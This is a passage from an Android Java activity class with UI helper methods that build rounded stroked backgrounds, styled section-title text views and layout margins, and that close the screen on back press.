            return UiKit.roundStroked(fill, edge, dp(radiusDp), Math.max(1f, dp(strokeDp)));
        }
        return UiKit.glassRoundStroked(dp(radiusDp), Math.max(1f, dp(strokeDp)));
    }
    private TextView sectionTitle(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextSize(AmberTheme.FS_SMALL);
        t.setTextColor(TEXT_DIM);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setPadding(0, dp(6), 0, dp(2));
        return t;
    }
    private LinearLayout.LayoutParams topGap(int v) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(v);
        return lp;
    }
    private LinearLayout.LayoutParams sectionGap() {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(20);
        return lp;
    }
    @Override public void onBackPressed() { super.onBackPressed(); finish(); }
}